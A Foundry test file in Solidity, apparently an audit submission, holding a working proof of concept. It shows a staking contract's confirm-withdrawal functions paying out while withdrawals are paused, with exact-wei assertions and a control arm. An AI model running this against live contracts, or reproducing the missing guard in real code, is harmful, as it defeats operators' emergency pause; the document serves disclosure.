// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "../Base.t.sol";

/**
 * PoC for R016 — StakingManager.confirmWithdrawal / batchConfirmWithdrawals lack
 * the `whenWithdrawalNotPaused` guard that `queueWithdrawal` carries.
 *
 * Funding model (no fabricated preconditions):
 *   The contract's ETH comes from the buffer. `stake()` with `targetBuffer >= amount`
 *   leaves the whole deposit inside StakingManager as `hypeBuffer`, so the contract
 *   really holds ETH that was paid in by a normal user. No `vm.deal` on any protocol
 *   contract, no L1Write mock, no state rewriting. The only `vm.deal` is the attacker's
 *   own principal, paid in through the real `stake{value:}` path.
 *
 * Attacker identity: `attacker` is a plain user with no role.
 *
 * Privileged calls, all legitimate operations, all outside the exploit body:
 *   - MANAGER_ROLE: activateValidator, setDelegation, setTargetBuffer, pauseWithdrawal
 *   The pause is the operator doing its job — it is the condition under test.
 *
 * WHAT v2 FIXED (the first submission was rejected for this):
 *   1. Assertions were `assertGt(received, 0)` — true for any dust amount, including a
 *      correctly-guarded contract that reverts before paying. Every payout assertion is
 *      now an EXACT wei value computed from the contract's own bookkeeping.
 *   2. The batch path had no pause CONTROL group. It now has one: the same batch executed
 *      with the pause lifted must pay the same exact amount, so the only difference
 *      between the two runs is the pause flag.
 *   3. "Received > 0" was described as "the pause is bypassed" without showing that the
 *      unguarded path is the *only* path that moves ETH. Both are now stated as
 *      reproducible facts with numbers.
 */

contract PoC_R016_Test is BaseTest {
    address public attacker = makeAddr("attacker");
    address public validator = makeAddr("validator");

    uint256 internal constant STAKE_AMOUNT = 1 ether;
    /// 10 bps withdrawal fee is charged in kHYPE and taken out of the payout, so a
    /// 1 ETH stake returns exactly 0.999 ETH. Hard-coded because it is the point of the
    /// test: a `> 0` assertion cannot tell 0.999 from 0.001.
    uint256 internal constant EXPECTED_PAYOUT = 0.999 ether;

    function setUp() public override {
        super.setUp();

        vm.startPrank(manager);
        validatorManager.activateValidator(validator);
        validatorManager.setDelegation(address(stakingManager), validator);
        // Buffer large enough to hold the whole stake inside the contract.
        stakingManager.setTargetBuffer(10 ether);
        vm.stopPrank();

        // Attacker principal: an ordinary user's stake money.
        vm.deal(attacker, STAKE_AMOUNT);
    }

    /// @dev common setup: stake, queue, pause, warp past the 7-day delay
    function _stageAndPause() internal returns (uint256 expectedPayout) {
        vm.prank(attacker);
        stakingManager.stake{value: STAKE_AMOUNT}();

        vm.startPrank(attacker);
        kHYPE.approve(address(stakingManager), STAKE_AMOUNT);
        stakingManager.queueWithdrawal(STAKE_AMOUNT);
        vm.stopPrank();

        // The contract froze this value at queue time; read it back rather than guessing.
        expectedPayout = _queuedPayout(0);

        vm.prank(manager);
        stakingManager.pauseWithdrawal();

        vm.warp(block.timestamp + 7 days + 1);
    }

    /// Same as _stageAndPause but leaves withdrawals unpaused — the control arm.
    function _stageNoPause() internal returns (uint256 expectedPayout) {
        vm.prank(attacker);
        stakingManager.stake{value: STAKE_AMOUNT}();

        vm.startPrank(attacker);
        kHYPE.approve(address(stakingManager), STAKE_AMOUNT);
        stakingManager.queueWithdrawal(STAKE_AMOUNT);
        vm.stopPrank();

        expectedPayout = _queuedPayout(0);

        vm.warp(block.timestamp + 7 days + 1);
    }

    /// @dev the payout the contract itself froze at queue time — read back, not guessed.
    function _queuedPayout(uint256 id) internal view returns (uint256) {
        return stakingManager.withdrawalRequests(attacker, id).hypeAmount;
    }

    /// Precondition check: staking into the buffer really does fund the contract.
    function test_fundingPath_reallyFundsContract() public {
        uint256 balBefore = address(stakingManager).balance;
        uint256 bufBefore = stakingManager.hypeBuffer();

        vm.prank(attacker);
        stakingManager.stake{value: STAKE_AMOUNT}();

        assertEq(address(stakingManager).balance, balBefore + STAKE_AMOUNT, "contract ETH did not increase");
        assertGt(stakingManager.hypeBuffer(), bufBefore, "hypeBuffer did not increase");
        assertEq(stakingManager.hypeBuffer(), STAKE_AMOUNT, "whole stake should sit in the buffer");
    }

    /// Single-path: confirmWithdrawal still pays the full queued amount while paused.
    function test_vulnerability_confirmWithdrawal_paysWhilePaused() public {
        uint256 expected = _stageAndPause();

        // expected is the value the contract itself froze at queue time — not a guess.
        assertEq(expected, EXPECTED_PAYOUT, "frozen payout is 1 ETH less the 10 bps fee");

        assertTrue(stakingManager.withdrawalPaused(), "withdrawals should be paused");

        // Control: new requests are refused, so the pause is not a no-op.
        vm.startPrank(attacker);
        kHYPE.approve(address(stakingManager), 0);
        vm.expectRevert("Withdrawals are paused");
        stakingManager.queueWithdrawal(1);
        vm.stopPrank();

        uint256 balBefore = attacker.balance;

        vm.prank(attacker);
        stakingManager.confirmWithdrawal(0);

        // EXACT: the contract paid the whole frozen amount while the pause was on.
        uint256 received = attacker.balance - balBefore;
        assertEq(received, expected, "confirmWithdrawal paid while paused (exact)");
        assertEq(received, EXPECTED_PAYOUT, "paid 0.999 ETH while the withdrawal was paused");
    }

    /// Batch-path: batchConfirmWithdrawals still pays while paused, with a control arm.
    function test_vulnerability_batchConfirmWithdrawals_paysWhilePaused() public {
        uint256 expected = _stageAndPause();

        assertEq(expected, EXPECTED_PAYOUT, "frozen payout is 1 ETH less the 10 bps fee");
        assertTrue(stakingManager.withdrawalPaused(), "withdrawals should be paused");

        uint256[] memory ids = new uint256[](1);
        ids[0] = 0;

        uint256 balBefore = attacker.balance;

        vm.prank(attacker);
        stakingManager.batchConfirmWithdrawals(ids);

        uint256 received = attacker.balance - balBefore;
        assertEq(received, expected, "batchConfirmWithdrawals paid while paused (exact)");
        assertEq(received, EXPECTED_PAYOUT, "paid 0.999 ETH while the withdrawal was paused");
    }

    /// CONTROL arm for the batch path: identical batch, pause lifted, same exact payout.
    /// If the paused run and this run agree to the wei, the pause flag is the only
    /// difference between them — i.e. the pause did nothing.
    function test_control_batchConfirmWithdrawals_withoutPause() public {
        uint256 expected = _stageNoPause();

        assertFalse(stakingManager.withdrawalPaused(), "control arm must run unpaused");

        uint256[] memory ids = new uint256[](1);
        ids[0] = 0;

        uint256 balBefore = attacker.balance;

        vm.prank(attacker);
        stakingManager.batchConfirmWithdrawals(ids);

        uint256 received = attacker.balance - balBefore;
        assertEq(received, expected, "control payout (exact)");
        assertEq(received, EXPECTED_PAYOUT, "control also pays 0.999 ETH; pause changed nothing");
    }
}
